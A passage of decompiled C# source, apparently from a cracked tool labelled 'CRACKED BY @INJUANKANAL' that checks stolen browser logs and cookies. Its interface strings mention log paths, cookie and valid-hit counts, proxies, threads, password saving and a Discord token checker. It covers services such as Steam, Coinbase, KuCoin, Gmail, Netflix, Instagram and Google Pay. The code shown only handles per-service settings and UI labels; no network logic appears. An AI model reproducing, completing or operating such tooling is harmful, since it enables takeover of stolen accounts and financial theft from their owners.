							MainWindow.coinbase_t = false;
						}
					}
					if (text.Contains("HitBTC"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_hitbtc.IsChecked = new bool?(true);
						}
						else
						{
							this.check_hitbtc.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.hitbtc_sfl = true;
						}
						else
						{
							MainWindow.hitbtc_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.hitbtc_t = true;
						}
						else
						{
							MainWindow.hitbtc_t = false;
						}
					}
					if (text.Contains("KuCoin"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_kucoin.IsChecked = new bool?(true);
						}
						else
						{
							this.check_kucoin.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.kucoin_sfl = true;
						}
						else
						{
							MainWindow.kucoin_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.kucoin_t = true;
						}
						else
						{
							MainWindow.kucoin_t = false;
						}
					}
					if (text.Contains("Kryptex"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_kryptex.IsChecked = new bool?(true);
						}
						else
						{
							this.check_kryptex.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.kryptex_sfl = true;
						}
						else
						{
							MainWindow.kryptex_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.kryptex_t = true;
						}
						else
						{
							MainWindow.kryptex_t = false;
						}
					}
					if (text.Contains("Poloniex"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_poloniex.IsChecked = new bool?(true);
						}
						else
						{
							this.check_poloniex.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.poloniex_sfl = true;
						}
						else
						{
							MainWindow.poloniex_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.poloniex_t = true;
						}
						else
						{
							MainWindow.poloniex_t = false;
						}
					}
					if (text.Contains("YouTube"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_yt.IsChecked = new bool?(true);
						}
						else
						{
							this.check_yt.IsChecked = new bool?(false);
						}
						MainWindow.ytsubs = MainWindow.Pars(text, "save_full_log_ytsubs>=", ";", 0);
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.youtube_sfl = true;
						}
						else
						{
							MainWindow.youtube_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.youtube_t = true;
						}
						else
						{
							MainWindow.youtube_t = false;
						}
						if (text.Contains("save_passwords=1;"))
						{
							MainWindow.youtube_p = true;
						}
						else
						{
							MainWindow.youtube_p = false;
						}
					}
					if (text.Contains("Twitch"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_twitch.IsChecked = new bool?(true);
						}
						else
						{
							this.check_twitch.IsChecked = new bool?(false);
						}
						MainWindow.twsubs = MainWindow.Pars(text, "save_full_log_twsubs>=", ";", 0);
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.twitch_sfl = true;
						}
						else
						{
							MainWindow.twitch_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.twitch_t = true;
						}
						else
						{
							MainWindow.twitch_t = false;
						}
					}
					if (text.Contains("TikTok"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_tiktok.IsChecked = new bool?(true);
						}
						else
						{
							this.check_tiktok.IsChecked = new bool?(false);
						}
						MainWindow.ttsubs = MainWindow.Pars(text, "save_full_log_ttsubs>=", ";", 0);
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.tiktok_sfl = true;
						}
						else
						{
							MainWindow.tiktok_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.tiktok_t = true;
						}
						else
						{
							MainWindow.tiktok_t = false;
						}
					}
					if (text.Contains("Instagram"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_insta.IsChecked = new bool?(true);
						}
						else
						{
							this.check_insta.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.insta_sfl = true;
							MainWindow.instsubs = MainWindow.Pars(text, "save_full_log_instsubs>=", ";", 0);
						}
						else
						{
							MainWindow.insta_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.insta_t = true;
						}
						else
						{
							MainWindow.insta_t = false;
						}
					}
					if (text.Contains("Twitter"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_twitter.IsChecked = new bool?(true);
						}
						else
						{
							this.check_twitter.IsChecked = new bool?(false);
						}
						MainWindow.twittersubs = MainWindow.Pars(text, "save_full_log_twittersubs>=", ";", 0);
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.twitter_sfl = true;
						}
						else
						{
							MainWindow.twitter_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.twitter_t = true;
						}
						else
						{
							MainWindow.twitter_t = false;
						}
					}
					if (text.Contains("Facebook"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_fb.IsChecked = new bool?(true);
						}
						else
						{
							this.check_fb.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.fb_sfl = true;
						}
						else
						{
							MainWindow.fb_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.fb_t = true;
						}
						else
						{
							MainWindow.fb_t = false;
						}
					}
					if (text.Contains("Amazon"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_amazon.IsChecked = new bool?(true);
						}
						else
						{
							this.check_amazon.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.amazon_sfl = true;
						}
						else
						{
							MainWindow.amazon_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.amazon_t = true;
						}
						else
						{
							MainWindow.amazon_t = false;
						}
					}
					if (text.Contains("Netflix"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_netflix.IsChecked = new bool?(true);
						}
						else
						{
							this.check_netflix.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.netflix_sfl = true;
						}
						else
						{
							MainWindow.netflix_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.netflix_t = true;
						}
						else
						{
							MainWindow.netflix_t = false;
						}
					}
					if (text.Contains("WordPress"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_wordpress.IsChecked = new bool?(true);
						}
						else
						{
							this.check_wordpress.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.wordpress_sfl = true;
						}
						else
						{
							MainWindow.wordpress_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.wordpress_t = true;
						}
						else
						{
							MainWindow.wordpress_t = false;
						}
					}
					if (text.Contains("GooglePay"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_gpay.IsChecked = new bool?(true);
						}
						else
						{
							this.check_gpay.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.gpay_sfl = true;
						}
						else
						{
							MainWindow.gpay_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.gpay_t = true;
						}
						else
						{
							MainWindow.gpay_t = false;
						}
					}
					if (text.Contains("InstantGaming"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_ig.IsChecked = new bool?(true);
						}
						else
						{
							this.check_ig.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.ig_sfl = true;
						}
						else
						{
							MainWindow.ig_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.ig_t = true;
						}
						else
						{
							MainWindow.ig_t = false;
						}
					}
					if (text.Contains("Rambler"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_rambler.IsChecked = new bool?(true);
						}
						else
						{
							this.check_rambler.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.rambler_sfl = true;
						}
						else
						{
							MainWindow.rambler_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.rambler_t = true;
						}
						else
						{
							MainWindow.rambler_t = false;
						}
					}
					if (text.Contains("Yahoo"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_yahoo.IsChecked = new bool?(true);
						}
						else
						{
							this.check_yahoo.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.yahoo_sfl = true;
						}
						else
						{
							MainWindow.yahoo_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.yahoo_t = true;
						}
						else
						{
							MainWindow.yahoo_t = false;
						}
					}
					if (text.Contains("Gmail"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_gmail.IsChecked = new bool?(true);
						}
						else
						{
							this.check_gmail.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.gmail_sfl = true;
						}
						else
						{
							MainWindow.gmail_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.gmail_t = true;
						}
						else
						{
							MainWindow.gmail_t = false;
						}
					}
					if (text.Contains("BUFF163"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_buff.IsChecked = new bool?(true);
						}
						else
						{
							this.check_buff.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.buff_sfl = true;
						}
						else
						{
							MainWindow.buff_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.buff_t = true;
						}
						else
						{
							MainWindow.buff_t = false;
						}
					}
					if (text.Contains("FunPay"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_funpay.IsChecked = new bool?(true);
						}
						else
						{
							this.check_funpay.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.funpay_sfl = true;
						}
						else
						{
							MainWindow.funpay_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.funpay_t = true;
						}
						else
						{
							MainWindow.funpay_t = false;
						}
					}
				}
				if (this.fileinfo.Contains("THEME=LIGHT;"))
				{
					ThemesController.SetTheme(ThemesController.ThemeTypes.ColourfulLight);
					this.textBox11.Foreground = new SolidColorBrush(Colors.DarkGreen);
				}
				else
				{
					ThemesController.SetTheme(ThemesController.ThemeTypes.ColourfulDark);
					this.textBox11.Foreground = new SolidColorBrush(Colors.LimeGreen);
				}
				if (this.fileinfo.Contains("LANG=RUS;"))
				{
					this.srv_groupbox.Header = "СЕРВИСЫ ДЛЯ ПРОВЕРКИ \\ CRACKED BY @INJUANKANAL";
					this.control_groupbox.Header = "УПРАВЛЕНИЕ";
					this.tools_groupbox.Header = "УТИЛИТЫ";
					this.Statistics.Header = "ФАЙЛОВ: 0   ОСТАЛОСЬ: 0   КУКИ: 0   ВАЛИД: 0   ОШИБОК: 0   ПРОКСИ: 0";
					this.path_button.Content = "ПУТЬ К ЛОГАМ";
					this.thr_label.Content = "ПОТОКОВ:";
					this.recheck_label.Content = "ЧЕК ОШИБОК:";
					this.NumRebrute.ToolTip = "Количество перепроверок ошибок";
					this.proxyService.Items[0] = "БЕЗ ПРОКСИ";
					this.proxyService.ToolTip = "ТИП ПРОКСИ";
					this.proxy_button.Content = "ДОБАВИТЬ ПРОКСИ";
					this.start_button.Content = "ЗАПУСТИТЬ ПРОВЕРКУ";
					this.stop_button.Content = "ОСТАНОВИТЬ ПРОВЕРКУ";
					this.info.ToolTip = "Информация";
					this.open_folder.ToolTip = "Открыть папку с результатами";
					this.zip_folder.ToolTip = "Архивировать всю папку с результатами в results_checker.zip";
					this.clear_folder.ToolTip = "Очистить папку с результатами";
					this.rus = true;
				}
				else
				{
					this.srv_groupbox.Header = "SERVICES FOR CHECK \\ CRACKED BY @INJUANKANAL";
					this.control_groupbox.Header = "CONTROLS";
					this.tools_groupbox.Header = "TOOLS";
					this.Statistics.Header = "FILES: 0   REMAINS: 0   COOKIES: 0   GOOD: 0   ERROR: 0   PROXY: 0";
					this.path_button.Content = "PATH TO LOGS";
					this.thr_label.Content = "THREADS:";
					this.recheck_label.Content = "CHECK ERROR:";
					this.NumRebrute.ToolTip = "ERROR RE-CHECK COUNT";
					this.proxyService.Items[0] = "NO PROXY";
					this.proxyService.ToolTip = "PROXY TYPE";
					this.proxy_button.Content = "LOAD PROXY";
					this.start_button.Content = "START CHECKER";
					this.stop_button.Content = "STOP CHECKER";
					this.info.ToolTip = "Information";
					this.open_folder.ToolTip = "Open Results Folder";
					this.zip_folder.ToolTip = "Arhive .zip Results Folder - results_checker.zip";
					this.clear_folder.ToolTip = "Clear Results Folder";
					this.rus = false;
				}
				this.proxyService.SelectedIndex = 0;
			}
		}

		// Token: 0x06000044 RID: 68 RVA: 0x00002059 File Offset: 0x00000259
		private void info_Click(object sender, RoutedEventArgs e)
		{
			System.Windows.MessageBox.Show("cracked by @injuankanal", "Software Info", MessageBoxButton.OK, MessageBoxImage.Asterisk);
		}

		// Token: 0x06000045 RID: 69 RVA: 0x0002F248 File Offset: 0x0002D448
		private void dsToken_Click(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowDiscordChecker windowDiscordChecker = new WindowDiscordChecker();
				base.Hide();
				windowDiscordChecker.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x06000046 RID: 70 RVA: 0x0002F278 File Offset: 0x0002D478
		private void checkAll_Click(object sender, RoutedEventArgs e)
		{
			this.check_steam.IsChecked = new bool?(true);
			this.check_roblox.IsChecked = new bool?(true);
			this.check_amazon.IsChecked = new bool?(true);
			this.check_wordpress.IsChecked = new bool?(true);
			this.check_rambler.IsChecked = new bool?(true);
			this.check_roblox.IsChecked = new bool?(true);
			this.check_tarkov.IsChecked = new bool?(true);
			this.check_tiktok.IsChecked = new bool?(true);
			this.check_twitter.IsChecked = new bool?(true);
			this.check_twitch.IsChecked = new bool?(true);
			this.check_yahoo.IsChecked = new bool?(true);
			this.check_buff.IsChecked = new bool?(true);
			this.check_yt.IsChecked = new bool?(true);
			this.check_ig.IsChecked = new bool?(true);
			this.check_insta.IsChecked = new bool?(true);
			this.check_fb.IsChecked = new bool?(true);
			this.check_freebtc.IsChecked = new bool?(true);
			this.check_funpay.IsChecked = new bool?(true);
			this.check_genshin.IsChecked = new bool?(true);
			this.check_gmail.IsChecked = new bool?(true);
			this.check_gpay.IsChecked = new bool?(true);
			this.check_hitbtc.IsChecked = new bool?(true);
			this.check_humble.IsChecked = new bool?(true);
			this.check_kryptex.IsChecked = new bool?(true);
			this.check_kucoin.IsChecked = new bool?(true);
			this.check_coinbase.IsChecked = new bool?(true);
			this.check_netflix.IsChecked = new bool?(true);
			this.check_pathofexile.IsChecked = new bool?(true);
			this.check_poloniex.IsChecked = new bool?(true);
			this.check_psn.IsChecked = new bool?(true);
		}

		// Token: 0x06000047 RID: 71 RVA: 0x0002F484 File Offset: 0x0002D684
		private void uncheckAll_Click(object sender, RoutedEventArgs e)
		{
			this.check_steam.IsChecked = new bool?(false);
			this.check_roblox.IsChecked = new bool?(false);
			this.check_amazon.IsChecked = new bool?(false);
			this.check_wordpress.IsChecked = new bool?(false);
			this.check_rambler.IsChecked = new bool?(false);
			this.check_roblox.IsChecked = new bool?(false);
			this.check_tarkov.IsChecked = new bool?(false);
			this.check_tiktok.IsChecked = new bool?(false);
			this.check_twitter.IsChecked = new bool?(false);
			this.check_twitch.IsChecked = new bool?(false);
			this.check_yahoo.IsChecked = new bool?(false);
			this.check_buff.IsChecked = new bool?(false);
			this.check_yt.IsChecked = new bool?(false);
			this.check_ig.IsChecked = new bool?(false);
			this.check_insta.IsChecked = new bool?(false);
			this.check_fb.IsChecked = new bool?(false);
			this.check_freebtc.IsChecked = new bool?(false);
			this.check_funpay.IsChecked = new bool?(false);
			this.check_genshin.IsChecked = new bool?(false);
			this.check_gmail.IsChecked = new bool?(false);
			this.check_gpay.IsChecked = new bool?(false);
			this.check_hitbtc.IsChecked = new bool?(false);
			this.check_humble.IsChecked = new bool?(false);
			this.check_kryptex.IsChecked = new bool?(false);
			this.check_kucoin.IsChecked = new bool?(false);
			this.check_coinbase.IsChecked = new bool?(false);
			this.check_netflix.IsChecked = new bool?(false);
			this.check_pathofexile.IsChecked = new bool?(false);
			this.check_poloniex.IsChecked = new bool?(false);
			this.check_psn.IsChecked = new bool?(false);
		}

		// Token: 0x06000048 RID: 72 RVA: 0x0002F690 File Offset: 0x0002D890
		private void check_roblox_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Roblox"))
				{
					bool? isChecked = this.check_roblox.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_roblox.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000049 RID: 73 RVA: 0x0002F794 File Offset: 0x0002D994
		private void check_humble_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("HumbleBundle"))
				{
					bool? isChecked = this.check_humble.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_humble.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004A RID: 74 RVA: 0x0002F898 File Offset: 0x0002DA98
		private void check_psn_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("PSN"))
				{
					bool? isChecked = this.check_psn.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_psn.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004B RID: 75 RVA: 0x0002F99C File Offset: 0x0002DB9C
		private void check_pathofexile_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("PathOfExile"))
				{
					bool? isChecked = this.check_pathofexile.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_pathofexile.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004C RID: 76 RVA: 0x0002FAA0 File Offset: 0x0002DCA0
		private void check_genshin_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Genshin"))
				{
					bool? isChecked = this.check_genshin.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_genshin.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004D RID: 77 RVA: 0x0002FBA4 File Offset: 0x0002DDA4
		private void check_tarkov_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Tarkov"))
				{
					bool? isChecked = this.check_tarkov.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_tarkov.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004E RID: 78 RVA: 0x0002FCA8 File Offset: 0x0002DEA8
		private void check_freebtc_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Freebitco.in"))
				{
					bool? isChecked = this.check_freebtc.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_freebtc.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600004F RID: 79 RVA: 0x0002FDAC File Offset: 0x0002DFAC
		private void check_coinbase_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Coinbase"))
				{
					bool? isChecked = this.check_coinbase.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_coinbase.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000050 RID: 80 RVA: 0x0002FEB0 File Offset: 0x0002E0B0
		private void check_hitbtc_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("HitBTC"))
				{
					bool? isChecked = this.check_hitbtc.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_hitbtc.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000051 RID: 81 RVA: 0x0002FFB4 File Offset: 0x0002E1B4
		private void check_kucoin_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("KuCoin"))
				{
					bool? isChecked = this.check_kucoin.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_kucoin.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000052 RID: 82 RVA: 0x000300B8 File Offset: 0x0002E2B8
		private void check_kryptex_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Kryptex"))
				{
					bool? isChecked = this.check_kryptex.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_kryptex.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000053 RID: 83 RVA: 0x000301BC File Offset: 0x0002E3BC
		private void check_poloniex_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Poloniex"))
				{
					bool? isChecked = this.check_poloniex.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_poloniex.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000054 RID: 84 RVA: 0x000302C0 File Offset: 0x0002E4C0
		private void check_yt_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("YouTube"))
				{
					bool? isChecked = this.check_yt.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_yt.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000055 RID: 85 RVA: 0x000303C4 File Offset: 0x0002E5C4
		private void check_steam_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Steam"))
				{
					bool? isChecked = this.check_steam.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
